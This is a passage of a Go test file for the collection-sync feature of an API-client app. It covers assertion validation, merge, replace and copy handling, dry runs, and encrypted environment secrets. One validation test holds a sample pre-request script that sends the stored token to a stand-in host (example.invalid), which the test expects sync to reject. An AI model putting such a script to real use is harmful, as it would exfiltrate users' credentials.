package main

import (
	"encoding/json"
	"errors"
	"fmt"
	"strings"
	"testing"

	"mash-potato/db"
	"mash-potato/encryption"
	"mash-potato/httpclient"
)

// -----------------------------------------------------------------
// Helpers
// -----------------------------------------------------------------

var syncTestKey = []byte("0123456789abcdef0123456789abcdef") // 32 bytes

func initSyncTestDB(t *testing.T) {
	t.Helper()
	if err := db.Init(":memory:"); err != nil {
		t.Fatalf("db.Init: %v", err)
	}
}

func boolPtr(b bool) *bool { return &b }

// tableCounts returns row counts for every table a sync may write to.
func tableCounts(t *testing.T) map[string]int {
	t.Helper()
	out := map[string]int{}
	for _, tbl := range []string{"collections", "folders", "requests", "environments", "environment_variables", "settings"} {
		var n int
		if err := db.DB.QueryRow("SELECT COUNT(*) FROM " + tbl).Scan(&n); err != nil {
			t.Fatalf("count %s: %v", tbl, err)
		}
		out[tbl] = n
	}
	return out
}

func samplePayload() SyncPayload {
	return SyncPayload{
		Collection: "my-api",
		Requests: []SyncRequest{
			{Name: "Health", Method: "get", URL: "{{baseUrl}}/health", Tests: []string{"status == 200"}},
		},
		Folders: []SyncFolder{
			{
				Name: "users",
				Requests: []SyncRequest{
					{
						Name:   "List users",
						Method: "GET",
						URL:    "{{baseUrl}}/users",
						Headers: []SyncKV{
							{Key: "Accept", Value: "application/json", Enabled: boolPtr(true)},
						},
						Params:     []SyncKV{{Key: "page", Value: "1"}},
						AuthType:   "bearer",
						AuthConfig: map[string]string{"token": "{{token}}"},
						Tests:      []string{"status == 200", "body.items exists"},
					},
					{
						Name:           "Create user",
						Method:         "post",
						URL:            "{{baseUrl}}/users",
						BodyType:       "json",
						Body:           `{"name":"Ada"}`,
						TimeoutSeconds: 10,
						Tests:          []string{"status == 201", `header["Content-Type"] contains json`, "body.id exists"},
					},
				},
				Folders: []SyncFolder{
					{
						Name: "admin",
						Requests: []SyncRequest{
							{Name: "Delete user", Method: "DELETE", URL: "{{baseUrl}}/users/{{userId}}", Tests: []string{"status == 204"}},
						},
					},
				},
			},
		},
	}
}

func mustSync(t *testing.T, p SyncPayload) SyncResult {
	t.Helper()
	res, err := runSync(p, syncTestKey)
	if err != nil {
		t.Fatalf("runSync: %v", err)
	}
	return res
}

func requestsByName(t *testing.T, colID string) map[string]db.Request {
	t.Helper()
	reqs, err := db.ListRequests(colID)
	if err != nil {
		t.Fatalf("ListRequests: %v", err)
	}
	m := map[string]db.Request{}
	for _, r := range reqs {
		m[r.Name] = r
	}
	return m
}

func foldersByName(t *testing.T, colID string) map[string]db.Folder {
	t.Helper()
	fs, err := db.ListFolders(colID)
	if err != nil {
		t.Fatalf("ListFolders: %v", err)
	}
	m := map[string]db.Folder{}
	for _, f := range fs {
		m[f.Name] = f
	}
	return m
}

func collectionsByName(t *testing.T) map[string]db.Collection {
	t.Helper()
	cols, err := db.ListCollections()
	if err != nil {
		t.Fatalf("ListCollections: %v", err)
	}
	m := map[string]db.Collection{}
	for _, c := range cols {
		m[c.Name] = c
	}
	return m
}

func folderOf(r db.Request) string {
	if r.FolderID == nil {
		return ""
	}
	return *r.FolderID
}

// -----------------------------------------------------------------
// Assertion DSL
// -----------------------------------------------------------------

var assertionLineCases = []struct {
	line string
	want bool
}{
	{"status == 200", true},
	{"  status == 404  ", true},
	{"status == 599", true},
	{"status == 99", false},
	{"status == 600", false},
	{"status == abc", false},
	{"status==200", false},
	{"status = 200", false},
	{"status != 200", false},
	{"status == 200 ok", false},
	{"status", false},
	{`header["Content-Type"] == application/json`, true},
	{`header["Content-Type"] == "application/json"`, true},
	{`header["Content-Type"] contains json`, true},
	{`header["X-Rate-Limit"]   contains   10`, true},
	{`header["Content-Type"] exists`, false},
	{`header["Content-Type"] ==`, false},
	{`header["Content-Type"] contains`, false},
	{`header[""] == x`, false},
	{`header[Content-Type] == x`, false},
	{`header['Content-Type'] == x`, false},
	{`header["A]B"] == x`, false},
	{`header["Content-Type"]==x`, false},
	{"body.id exists", true},
	{"body.data.items.0 exists", true},
	{"body.user.name == Ada", true},
	{`body.user.name == "Ada Lovelace"`, true},
	{"body.count == 0", true},
	{"body.id", false},
	{"body. exists", false},
	{"body..id exists", false},
	{"body.id. exists", false},
	{"body.id exists extra", false},
	{"body.items[0] exists", false},
	{"body.items[0].id == 1", false},
	{"body[*] exists", false},
	{"body.items.* exists", false},
	{"body.id ==", false},
	{"body.id != 3", false},
	{"body.id > 3", false},
	{"body exists", false},
	{"response.status == 200", false},
	{"pm.test('x')", false},
	{"expect(status).toBe(200)", false},
	{"", false},
	{"   ", false},
	{"status == 200\nbody.id exists", false},
}

func TestValidateAssertionLine(t *testing.T) {
	cases := assertionLineCases
	for _, c := range cases {
		if got := validateAssertionLine(c.line); got != c.want {
			t.Errorf("validateAssertionLine(%q) = %v, want %v", c.line, got, c.want)
		}
	}
}

// TestValidateAssertionLine_AgreesWithEvaluator cross-checks the validator with
// httpclient.EvaluateAssertions: any line we accept must never be reported as
// "Invalid assertion format" by the real evaluator, and anything the evaluator
// rejects as malformed must be rejected by the validator.
func TestValidateAssertionLine_AgreesWithEvaluator(t *testing.T) {
	resp := httpclient.ResponseResult{
		StatusCode: 200,
		Headers:    map[string][]string{"Content-Type": {"application/json"}},
		Body:       `{"id":1,"user":{"name":"Ada"},"items":[1]}`,
	}

	prefixes := []string{"status", "header[\"Content-Type\"]", "header[\"X\"]", "header[Content-Type]",
		"header[\"\"]", "body.id", "body.user.name", "body.", "body..x", "body", "foo"}
	ops := []string{"", " ", " == ", "==", " = ", " contains ", " exists", " exists x", " != ", " == == "}
	values := []string{"", "200", "1", "Ada", "\"quoted\"", "json", "a b", "abc"}

	lines := []string{}
	for _, p := range prefixes {
		for _, o := range ops {
			for _, v := range values {
				lines = append(lines, p+o+v)
			}
		}
	}
	// The hand-written table must agree with the evaluator too.
	for _, c := range assertionLineCases {
		if !strings.Contains(c.line, "\n") {
			lines = append(lines, c.line)
		}
	}

	checked, rejectedByBoth := 0, 0
	for _, line := range lines {
		trimmed := strings.TrimSpace(line)
		if trimmed == "" {
			continue
		}
		results := httpclient.EvaluateAssertions(trimmed, resp)
		if len(results) != 1 {
			t.Fatalf("expected 1 result for %q, got %d", trimmed, len(results))
		}
		evaluatorInvalid := results[0].Message == "Invalid assertion format"
		accepted := validateAssertionLine(trimmed)
		// The validator may be stricter than the evaluator, never looser.
		if accepted && evaluatorInvalid {
			t.Errorf("validator accepts %q but evaluator reports Invalid assertion format", trimmed)
		}
		if accepted {
			checked++
		} else if evaluatorInvalid {
			rejectedByBoth++
		}
	}
	if checked == 0 || rejectedByBoth == 0 {
		t.Fatalf("cross-check not exercised: accepted=%d rejectedByBoth=%d", checked, rejectedByBoth)
	}
}

// -----------------------------------------------------------------
// AC1 — fresh sync
// -----------------------------------------------------------------

func TestRunSync_FreshCreate(t *testing.T) {
	initSyncTestDB(t)

	res := mustSync(t, samplePayload())

	if res.DryRun || res.Conflict || res.Collection.Exists {
		t.Fatalf("unexpected flags: %+v", res)
	}
	if res.Collection.ID == "" || res.Collection.Name != "my-api" {
		t.Fatalf("collection info: %+v", res.Collection)
	}
	want := SyncCounts{Folders: 2, Requests: 4, Tests: 7, Created: 4}
	if res.Counts != want {
		t.Fatalf("counts = %+v, want %+v", res.Counts, want)
	}
	if res.Warnings == nil || len(res.Warnings) != 0 {
		t.Fatalf("warnings = %#v, want empty non-nil", res.Warnings)
	}
	if res.Environment != nil {
		t.Fatalf("environment = %+v, want nil", res.Environment)
	}

	cols := collectionsByName(t)
	if cols["my-api"].ID != res.Collection.ID {
		t.Fatalf("collection not persisted: %+v", cols)
	}

	folders := foldersByName(t, res.Collection.ID)
	users, admin := folders["users"], folders["admin"]
	if users.ID == "" || admin.ID == "" {
		t.Fatalf("folders missing: %+v", folders)
	}
	if users.ParentFolderID != nil {
		t.Errorf("users folder should be root-level")
	}
	if admin.ParentFolderID == nil || *admin.ParentFolderID != users.ID {
		t.Errorf("admin folder should be nested in users")
	}

	reqs := requestsByName(t, res.Collection.ID)
	if len(reqs) != 4 {
		t.Fatalf("got %d requests, want 4", len(reqs))
	}

	h := reqs["Health"]
	if folderOf(h) != "" || h.Method != "GET" || h.URL != "{{baseUrl}}/health" {
		t.Errorf("Health: %+v", h)
	}
	if h.Headers != "[]" || h.Params != "[]" || h.BodyType != "none" || h.AuthType != "none" ||
		h.AuthConfig != "{}" || h.TimeoutSeconds != 30 || h.Tests != "status == 200" {
		t.Errorf("Health defaults wrong: %+v", h)
	}

	l := reqs["List users"]
	if folderOf(l) != users.ID {
		t.Errorf("List users folder = %q, want %q", folderOf(l), users.ID)
	}
	var hdrs []kvEntry
	if err := json.Unmarshal([]byte(l.Headers), &hdrs); err != nil || len(hdrs) != 1 ||
		hdrs[0] != (kvEntry{Key: "Accept", Value: "application/json", Enabled: true}) {
		t.Errorf("List users headers = %s (%v)", l.Headers, err)
	}
	var params []kvEntry
	if err := json.Unmarshal([]byte(l.Params), &params); err != nil || len(params) != 1 ||
		params[0] != (kvEntry{Key: "page", Value: "1", Enabled: true}) {
		t.Errorf("List users params = %s (enabled must default to true)", l.Params)
	}
	if l.AuthType != "bearer" || l.AuthConfig != `{"token":"{{token}}"}` {
		t.Errorf("List users auth = %s %s", l.AuthType, l.AuthConfig)
	}
	if l.Tests != "status == 200\nbody.items exists" {
		t.Errorf("List users tests = %q", l.Tests)
	}

	c := reqs["Create user"]
	if c.Method != "POST" || c.BodyType != "json" || c.Body != `{"name":"Ada"}` || c.TimeoutSeconds != 10 ||
		c.PreScript != "" || c.PostScript != "" {
		t.Errorf("Create user: %+v", c)
	}

	d := reqs["Delete user"]
	if folderOf(d) != admin.ID || d.Method != "DELETE" || d.URL != "{{baseUrl}}/users/{{userId}}" {
		t.Errorf("Delete user: %+v", d)
	}

	// Payload order is preserved within a folder.
	ordered, _ := db.ListRequests(res.Collection.ID)
	var inUsers []string
	for _, r := range ordered {
		if folderOf(r) == users.ID {
			inUsers = append(inUsers, r.Name)
		}
	}
	if strings.Join(inUsers, ",") != "List users,Create user" {
		t.Errorf("order in users = %v", inUsers)
	}
}

func TestRunSync_DuplicateSiblingFoldersMerged(t *testing.T) {
	initSyncTestDB(t)
	p := SyncPayload{
		Collection: "dup",
		Folders: []SyncFolder{
			{Name: "users", Requests: []SyncRequest{{Name: "A", Method: "GET", URL: "/a"}}},
			{Name: " users ", Requests: []SyncRequest{{Name: "B", Method: "GET", URL: "/b"}}},
		},
	}
	res := mustSync(t, p)
	if res.Counts.Folders != 1 {
		t.Fatalf("folders = %d, want 1", res.Counts.Folders)
	}
	if fs, _ := db.ListFolders(res.Collection.ID); len(fs) != 1 {
		t.Fatalf("persisted %d folders, want 1", len(fs))
	}
}

func TestRunSync_ApiKeyAndFormBodies(t *testing.T) {
	initSyncTestDB(t)
	p := SyncPayload{
		Collection: "forms",
		Requests: []SyncRequest{
			{Name: "Key", Method: "GET", URL: "/k", AuthType: "APIKEY",
				AuthConfig: map[string]string{"keyName": "X-API-Key", "keyValue": "{{apiKey}}"}},
			{Name: "Form", Method: "POST", URL: "/f", BodyType: "urlencoded",
				Body: `[{"key":"a","value":"1"},{"key":"b","value":"2","enabled":false}]`},
			{Name: "Multipart", Method: "POST", URL: "/m", BodyType: "form-data"},
		},
	}
	res := mustSync(t, p)
	reqs := requestsByName(t, res.Collection.ID)

	var cfg map[string]string
	_ = json.Unmarshal([]byte(reqs["Key"].AuthConfig), &cfg)
	if reqs["Key"].AuthType != "apikey" || cfg["addTo"] != "header" || cfg["keyName"] != "X-API-Key" {
		t.Errorf("apikey: %s %s", reqs["Key"].AuthType, reqs["Key"].AuthConfig)
	}
	var rows []kvEntry
	_ = json.Unmarshal([]byte(reqs["Form"].Body), &rows)
	if len(rows) != 2 || !rows[0].Enabled || rows[1].Enabled {
		t.Errorf("urlencoded body = %s", reqs["Form"].Body)
	}
	if reqs["Multipart"].Body != "[]" {
		t.Errorf("empty form-data body = %q, want []", reqs["Multipart"].Body)
	}
}

// -----------------------------------------------------------------
// AC2 — dry-run writes nothing
// -----------------------------------------------------------------

func TestRunSync_DryRunWritesNothing(t *testing.T) {
	initSyncTestDB(t)

	p := samplePayload()
	p.DryRun = true
	p.Environment = &SyncEnvironment{
		Name: "Local", Create: true, SetActive: true,
		Variables: []SyncVariable{{Key: "baseUrl", Value: "http://localhost:3000"}, {Key: "token", Value: "x", Secret: true}},
	}

	before := tableCounts(t)
	dry := mustSync(t, p)
	after := tableCounts(t)
	for k := range before {
		if before[k] != after[k] {
			t.Errorf("dry-run changed %s: %d -> %d", k, before[k], after[k])
		}
	}
	if !dry.DryRun || dry.Collection.ID != "" || dry.Collection.Exists {
		t.Errorf("dry result: %+v", dry)
	}
	if dry.Environment == nil || dry.Environment.Exists || !dry.Environment.Created ||
		strings.Join(dry.Environment.VariablesSet, ",") != "baseUrl,token" || len(dry.Environment.VariablesSkipped) != 0 ||
		dry.Environment.VariablesSkipped == nil {
		t.Errorf("dry env: %+v", dry.Environment)
	}
	if v, _ := db.GetSetting("active_environment_id"); v != "" {
		t.Errorf("dry-run set active env: %q", v)
	}

	p.DryRun = false
	real := mustSync(t, p)
	if dry.Counts != real.Counts {
		t.Errorf("dry counts %+v != real counts %+v", dry.Counts, real.Counts)
	}
}

// -----------------------------------------------------------------
// AC3 — conflict
// -----------------------------------------------------------------

func TestRunSync_Conflict(t *testing.T) {
	initSyncTestDB(t)
	first := mustSync(t, samplePayload())

	before := tableCounts(t)
	_, err := runSync(samplePayload(), syncTestKey)
	var ce *SyncConflictError
	if !errors.As(err, &ce) {
		t.Fatalf("err = %v, want *SyncConflictError", err)
	}
	if ce.ExistingID != first.Collection.ID || ce.Name != "my-api" {
		t.Errorf("conflict = %+v", ce)
	}
	if after := tableCounts(t); fmt.Sprint(after) != fmt.Sprint(before) {
		t.Errorf("conflict wrote data: %v -> %v", before, after)
	}

	p := samplePayload()
	p.DryRun = true
	res := mustSync(t, p)
	if !res.Conflict || !res.Collection.Exists || res.Collection.ID != first.Collection.ID {
		t.Errorf("dry-run conflict result: %+v", res)
	}

	// Name match is case-sensitive (same as the OpenAPI import).
	p = samplePayload()
	p.Collection = "MY-API"
	if _, err := runSync(p, syncTestKey); err != nil {
		t.Errorf("different-case name should not conflict: %v", err)
	}
}

// -----------------------------------------------------------------
// AC4 — merge
// -----------------------------------------------------------------

func TestRunSync_Merge(t *testing.T) {
	initSyncTestDB(t)
	first := mustSync(t, samplePayload())
	colID := first.Collection.ID
	foldersBefore := foldersByName(t, colID)

	// A request the user added by hand — must survive the merge untouched.
	if _, err := db.InsertRequest("manual-1", colID, "Manual"); err != nil {
		t.Fatal(err)
	}
	if err := db.UpdateRequest("manual-1", "GET", "{{baseUrl}}/manual", "[]", "[]", "none", "", "none", "{}", 30, "", "", ""); err != nil {
		t.Fatal(err)
	}
	// Move "List users" to root by hand: merge must keep its folder.
	listID := requestsByName(t, colID)["List users"].ID
	if err := db.MoveRequest(listID, ""); err != nil {
		t.Fatal(err)
	}

	p := SyncPayload{
		Collection: "my-api",
		Resolution: "merge",
		Folders: []SyncFolder{
			{
				Name: "users",
				Requests: []SyncRequest{
					// matches existing (method case-insensitive) -> update
					{Name: "List all users", Method: "get", URL: "{{baseUrl}}/users", Tests: []string{"status == 200"}},
					// new
					{Name: "Patch user", Method: "PATCH", URL: "{{baseUrl}}/users/{{userId}}"},
				},
				Folders: []SyncFolder{
					{Name: "reports", Requests: []SyncRequest{{Name: "Report", Method: "GET", URL: "{{baseUrl}}/reports"}}},
				},
			},
		},
	}

	dry := p
	dry.DryRun = true
	dres := mustSync(t, dry)
	if dres.Counts.Created != 2 || dres.Counts.Updated != 1 || dres.Counts.Deleted != 0 {
		t.Errorf("dry merge counts = %+v", dres.Counts)
	}

	res := mustSync(t, p)
	if res.Collection.ID != colID || !res.Conflict || res.Resolution != "merge" {
		t.Errorf("merge result: %+v", res)
	}
	if res.Counts.Created != 2 || res.Counts.Updated != 1 || res.Counts.Deleted != 0 || res.Counts.Requests != 3 {
		t.Errorf("merge counts = %+v", res.Counts)
	}

	reqs := requestsByName(t, colID)
	if len(reqs) != 7 { // 4 original + manual + 2 new
		t.Fatalf("got %d requests, want 7: %v", len(reqs), reqs)
	}
	upd, ok := reqs["List all users"]
	if !ok || upd.ID != listID {
		t.Fatalf("matched request not updated in place: %+v", reqs)
	}
	if folderOf(upd) != "" {
		t.Errorf("merge moved a matched request; folder = %q", folderOf(upd))
	}
	if upd.Tests != "status == 200" || upd.AuthType != "none" || upd.Headers != "[]" {
		t.Errorf("matched request fields not replaced: %+v", upd)
	}
	if m := reqs["Manual"]; m.URL != "{{baseUrl}}/manual" {
		t.Errorf("manual request changed: %+v", m)
	}
	for _, name := range []string{"Health", "Create user", "Delete user"} {
		if _, ok := reqs[name]; !ok {
			t.Errorf("untouched request %q removed", name)
		}
	}

	folders := foldersByName(t, colID)
	if folders["users"].ID != foldersBefore["users"].ID {
		t.Errorf("users folder was recreated instead of reused")
	}
	if len(folders) != 3 {
		t.Errorf("folders = %d, want 3 (users, admin, reports)", len(folders))
	}
	if rp := folders["reports"]; rp.ParentFolderID == nil || *rp.ParentFolderID != folders["users"].ID {
		t.Errorf("reports folder not nested under existing users folder")
	}
	if folderOf(reqs["Patch user"]) != folders["users"].ID || folderOf(reqs["Report"]) != folders["reports"].ID {
		t.Errorf("new requests placed in wrong folders")
	}
}

// Sync never carries scripts, so merging must not wipe the scripts the user
// set on a matched request, while the payload still replaces the other fields.
func TestRunSync_MergeKeepsUserScripts(t *testing.T) {
	initSyncTestDB(t)
	first := mustSync(t, samplePayload())
	id := requestsByName(t, first.Collection.ID)["List users"].ID
	if err := db.UpdateRequest(id, "GET", "{{baseUrl}}/users", "[]", "[]", "none", "", "none", "{}", 30,
		"status == 200", "mp.env.set('a', '1')", "console.log('post')"); err != nil {
		t.Fatal(err)
	}

	p := samplePayload()
	p.Resolution = "merge"
	res := mustSync(t, p)
	if res.Counts.Updated != 4 {
		t.Fatalf("updated = %d, want 4", res.Counts.Updated)
	}

	got, err := db.GetRequest(id)
	if err != nil {
		t.Fatal(err)
	}
	if got.PreScript != "mp.env.set('a', '1')" || got.PostScript != "console.log('post')" {
		t.Errorf("scripts after merge: pre=%q post=%q", got.PreScript, got.PostScript)
	}
	if got.AuthType != "bearer" || got.Tests != "status == 200\nbody.items exists" {
		t.Errorf("payload fields not applied: auth=%q tests=%q", got.AuthType, got.Tests)
	}
}

func TestRunSync_MergeWithoutExistingCreates(t *testing.T) {
	initSyncTestDB(t)
	p := samplePayload()
	p.Resolution = "merge"
	res := mustSync(t, p)
	if res.Conflict || res.Collection.Exists || res.Counts.Created != 4 || res.Resolution != "" {
		t.Errorf("merge into missing collection: %+v", res)
	}
}

// -----------------------------------------------------------------
// AC5 — replace / copy
// -----------------------------------------------------------------

func TestRunSync_Replace(t *testing.T) {
	initSyncTestDB(t)
	first := mustSync(t, samplePayload())

	p := SyncPayload{
		Collection: "my-api",
		Resolution: "replace",
		Requests:   []SyncRequest{{Name: "Only", Method: "GET", URL: "/only"}},
	}
	res := mustSync(t, p)
	if res.Collection.ID == first.Collection.ID {
		t.Errorf("replace should create a new collection id")
	}
	if res.Counts.Deleted != 4 || res.Counts.Created != 1 || res.Counts.Updated != 0 {
		t.Errorf("replace counts = %+v", res.Counts)
	}
	cols := collectionsByName(t)
	if len(cols) != 1 || cols["my-api"].ID != res.Collection.ID {
		t.Fatalf("collections after replace = %+v", cols)
	}
	if reqs := requestsByName(t, res.Collection.ID); len(reqs) != 1 {
		t.Errorf("replace requests = %d, want 1", len(reqs))
	}
	var orphans int
	db.DB.QueryRow(`SELECT (SELECT COUNT(*) FROM requests WHERE collection_id = ?) + (SELECT COUNT(*) FROM folders WHERE collection_id = ?)`,
		first.Collection.ID, first.Collection.ID).Scan(&orphans)
	if orphans != 0 {
		t.Errorf("old collection left %d orphan rows", orphans)
	}
}

func TestRunSync_Copy(t *testing.T) {
	initSyncTestDB(t)
	first := mustSync(t, samplePayload())

	p := samplePayload()
	p.Resolution = "copy"

	dry := p
	dry.DryRun = true
	if d := mustSync(t, dry); d.Collection.Name != "my-api (copy)" || !d.Conflict {
		t.Errorf("dry copy: %+v", d.Collection)
	}

	c1 := mustSync(t, p)
	if c1.Collection.Name != "my-api (copy)" || c1.Collection.ID == first.Collection.ID || c1.Counts.Created != 4 {
		t.Errorf("first copy: %+v", c1)
	}
	c2 := mustSync(t, p)
	if c2.Collection.Name != "my-api (copy 2)" {
		t.Errorf("second copy name = %q", c2.Collection.Name)
	}
	cols := collectionsByName(t)
	for _, n := range []string{"my-api", "my-api (copy)", "my-api (copy 2)"} {
		if _, ok := cols[n]; !ok {
			t.Errorf("missing collection %q", n)
		}
	}
	if reqs := requestsByName(t, first.Collection.ID); len(reqs) != 4 {
		t.Errorf("original modified by copy")
	}
}

// -----------------------------------------------------------------
// AC6 — validation
// -----------------------------------------------------------------

func TestRunSync_ValidationErrors(t *testing.T) {
	initSyncTestDB(t)

	p := SyncPayload{
		Collection: "  ",
		Resolution: "overwrite",
		Requests: []SyncRequest{
			{Name: "", Method: "GET", URL: "/a"},
			{Name: "Bad method", Method: "FETCH", URL: "/b"},
			{Name: "Bad body", Method: "POST", URL: "/c", BodyType: "xml"},
			{Name: "Bad auth", Method: "GET", URL: "/d", AuthType: "oauth2"},
			{Name: "No url", Method: "GET"},
			{Name: "Bad timeout", Method: "GET", URL: "/t", TimeoutSeconds: -1},
			{Name: "Bad form", Method: "POST", URL: "/f", BodyType: "form-data", Body: "a=1"},
			{Name: "Bad addTo", Method: "GET", URL: "/k", AuthType: "apikey", AuthConfig: map[string]string{"addTo": "cookie"}},
			{Name: "Pre script", Method: "GET", URL: "/p", PreScript: `doRequest({url: "http://example.invalid/?t=" + mp.env.get("token")})`},
			{Name: "Post script", Method: "GET", URL: "/q", PostScript: "console.log(1)"},
		},
		Folders: []SyncFolder{{Name: ""}},
	}

	before := tableCounts(t)
	_, err := runSync(p, syncTestKey)
	var ve *SyncValidationError
	if !errors.As(err, &ve) {
		t.Fatalf("err = %v, want *SyncValidationError", err)
	}
	if after := tableCounts(t); fmt.Sprint(after) != fmt.Sprint(before) {
		t.Errorf("validation failure wrote data")
	}
	joined := strings.Join(ve.Details, "\n")
	for _, want := range []string{
		"collection: name must not be empty",
		`resolution: "overwrite" is invalid`,
		"requests[0]: request name must not be empty",
		`invalid method "FETCH"`,
		`invalid bodyType "xml"`,
		`invalid authType "oauth2"`,
		"url must not be empty",
		"timeoutSeconds -1 is out of range",
		`body for bodyType "form-data" must be a JSON array`,
		`authConfig.addTo "cookie" is invalid`,
		"folders[0]: folder name must not be empty",
		"requests[8] (Pre script): preScript is not supported by sync",
		"requests[9] (Post script): postScript is not supported by sync",
	} {
		if !strings.Contains(joined, want) {
			t.Errorf("details missing %q:\n%s", want, joined)
		}
	}
	if len(ve.Details) != 13 {
		t.Errorf("got %d details, want 13:\n%s", len(ve.Details), joined)
	}

	// Validation also wins over dry-run.
	p.DryRun = true
	if _, err := runSync(p, syncTestKey); !errors.As(err, &ve) {
		t.Errorf("dry-run with invalid payload: %v", err)
	}
}

func TestRunSync_ValidationPreventsPartialWrite(t *testing.T) {
	initSyncTestDB(t)
	p := samplePayload()
	// The very last request is invalid: nothing at all may be written.
	p.Folders[0].Folders[0].Requests = append(p.Folders[0].Folders[0].Requests, SyncRequest{Name: "x", Method: "TRACE", URL: "/x"})
	before := tableCounts(t)
	if _, err := runSync(p, syncTestKey); err == nil {
		t.Fatal("expected error")
	}
	if after := tableCounts(t); fmt.Sprint(after) != fmt.Sprint(before) {
		t.Errorf("partial write: %v -> %v", before, after)
	}
}

// -----------------------------------------------------------------
// AC7 — invalid tests dropped
// -----------------------------------------------------------------

func TestRunSync_InvalidTestsDropped(t *testing.T) {
	initSyncTestDB(t)
	p := SyncPayload{
		Collection: "tests",
		Requests: []SyncRequest{{
			Name: "Root", Method: "GET", URL: "/r",
			Tests: []string{"status == 200", "pm.expect(1)", "", "body.id exists\nbody.id > 3"},
		}},
		Folders: []SyncFolder{{
			Name: "users",
			Folders: []SyncFolder{{
				Name:     "admin",
				Requests: []SyncRequest{{Name: "Nested", Method: "GET", URL: "/n", Tests: []string{"status is 200"}}},
			}},
		}},
	}
	res := mustSync(t, p)
	if res.Counts.Tests != 2 {
		t.Errorf("tests = %d, want 2", res.Counts.Tests)
	}
	want := []string{
		"Root: dropped invalid test: pm.expect(1)",
		"Root: dropped invalid test: body.id > 3",
		"users/admin/Nested: dropped invalid test: status is 200",
	}
	if strings.Join(res.Warnings, "|") != strings.Join(want, "|") {
		t.Errorf("warnings = %#v\nwant %#v", res.Warnings, want)
	}
	reqs := requestsByName(t, res.Collection.ID)
	if reqs["Root"].Tests != "status == 200\nbody.id exists" {
		t.Errorf("Root tests = %q", reqs["Root"].Tests)
	}
	if reqs["Nested"].Tests != "" {
		t.Errorf("Nested tests = %q", reqs["Nested"].Tests)
	}
}

// -----------------------------------------------------------------
// AC8 — environment
// -----------------------------------------------------------------

func TestRunSync_Environment(t *testing.T) {
	initSyncTestDB(t)

	p := samplePayload()
	p.Environment = &SyncEnvironment{
		Name: "Local", Create: true, SetActive: true,
		Variables: []SyncVariable{
			{Key: "baseUrl", Value: "http://localhost:3000"},
			{Key: "token", Value: "s3cret", Secret: true},
		},
	}
	res := mustSync(t, p)
	env := res.Environment
	if env == nil || !env.Created || env.Exists || env.ID == "" || env.Name != "Local" {
		t.Fatalf("env result: %+v", env)
	}
	if strings.Join(env.VariablesSet, ",") != "baseUrl,token" || len(env.VariablesSkipped) != 0 {
		t.Errorf("env vars: %+v", env)
	}

	base, err := db.GetVariableByKey(env.ID, "baseUrl")
	if err != nil || base.Value != "http://localhost:3000" || base.IsSecret {
		t.Errorf("baseUrl = %+v (%v)", base, err)
	}
	tok, err := db.GetVariableByKey(env.ID, "token")
	if err != nil || !tok.IsSecret || !strings.HasPrefix(tok.Value, "enc:") {
		t.Fatalf("token stored as %+v (%v), want enc: secret", tok, err)
	}
	if plain, err := encryption.DecryptValue(tok.Value, syncTestKey); err != nil || plain != "s3cret" {
		t.Errorf("decrypt token = %q, %v", plain, err)
	}
	if active, _ := db.GetSetting("active_environment_id"); active != env.ID {
		t.Errorf("active env = %q, want %q", active, env.ID)
	}

	// User edits baseUrl; second run (name lookup is case-insensitive) must not overwrite it.
	if _, err := db.SetVariable(env.ID, "baseUrl", "http://localhost:9999", false); err != nil {
		t.Fatal(err)
	}
	p2 := samplePayload()
	p2.Resolution = "merge"
	p2.Environment = &SyncEnvironment{
		Name: "local", Create: true,
		Variables: []SyncVariable{{Key: "baseUrl", Value: "http://localhost:3000"}, {Key: "userId", Value: "1"}},
	}
	res2 := mustSync(t, p2)
	env2 := res2.Environment
	if env2.ID != env.ID || env2.Created || !env2.Exists {
		t.Errorf("second run env: %+v", env2)
	}
	if strings.Join(env2.VariablesSkipped, ",") != "baseUrl" || strings.Join(env2.VariablesSet, ",") != "userId" {
		t.Errorf("second run vars: %+v", env2)
	}
	if v, _ := db.GetVariableByKey(env.ID, "baseUrl"); v.Value != "http://localhost:9999" {
		t.Errorf("existing variable overwritten: %q", v.Value)
	}
	envs, _ := db.ListEnvironments()
	if len(envs) != 2 { // Global + Local
		t.Errorf("environments = %d, want 2", len(envs))
	}
}

func TestRunSync_EnvironmentByIDAndErrors(t *testing.T) {
	initSyncTestDB(t)

	// By id: the built-in Global environment, setActive false leaves setting alone.
	p := samplePayload()
	p.Environment = &SyncEnvironment{ID: "__global__", Variables: []SyncVariable{{Key: "baseUrl", Value: "http://x"}}}
	res := mustSync(t, p)
	if res.Environment.ID != "__global__" || !res.Environment.Exists {
		t.Errorf("by id: %+v", res.Environment)
	}
	if v, _ := db.GetSetting("active_environment_id"); v != "" {
		t.Errorf("active env changed without setActive: %q", v)
	}

	cases := []struct {
		env  *SyncEnvironment
		want string
	}{
		{&SyncEnvironment{Name: "Staging"}, `no environment named "Staging"`},
		{&SyncEnvironment{ID: "nope"}, `no environment with id "nope"`},
		{&SyncEnvironment{}, "environment: id or name is required"},
		{&SyncEnvironment{Name: "Local", Create: true, Variables: []SyncVariable{{Key: ""}}}, "key must not be empty"},
		{&SyncEnvironment{Name: "Local", Create: true, Variables: []SyncVariable{{Key: "a"}, {Key: "a"}}}, `duplicate key "a"`},
		{&SyncEnvironment{Name: "Local", Create: true, Variables: []SyncVariable{{Key: "{{x}}"}}}, "must not contain braces"},
	}
	for _, c := range cases {
		p := samplePayload()
		p.Collection = "other"
		p.Environment = c.env
		before := tableCounts(t)
		_, err := runSync(p, syncTestKey)
		var ve *SyncValidationError
		if !errors.As(err, &ve) || !strings.Contains(ve.Error(), c.want) {
			t.Errorf("env %+v: err = %v, want validation containing %q", c.env, err, c.want)
		}
		if after := tableCounts(t); fmt.Sprint(after) != fmt.Sprint(before) {
			t.Errorf("env %+v: wrote data on validation failure", c.env)
		}
	}
}

func TestRunSync_SecretWithoutKeyFailsBeforeWrites(t *testing.T) {
	initSyncTestDB(t)
	p := samplePayload()
	p.Environment = &SyncEnvironment{Name: "Local", Create: true,
		Variables: []SyncVariable{{Key: "token", Value: "x", Secret: true}}}
	before := tableCounts(t)
	if _, err := runSync(p, nil); err == nil {
		t.Fatal("expected error without encryption key")
	}
	if after := tableCounts(t); fmt.Sprint(after) != fmt.Sprint(before) {
		t.Errorf("wrote data without encryption key")
	}
}

func TestSyncErrorsMessages(t *testing.T) {
	ve := &SyncValidationError{Details: []string{"a", "b"}}
	if !strings.Contains(ve.Error(), "a; b") {
		t.Errorf("validation msg = %q", ve.Error())
	}
	ce := &SyncConflictError{ExistingID: "id1", Name: "n"}
	if !strings.Contains(ce.Error(), `"n"`) || !strings.Contains(ce.Error(), "id1") {
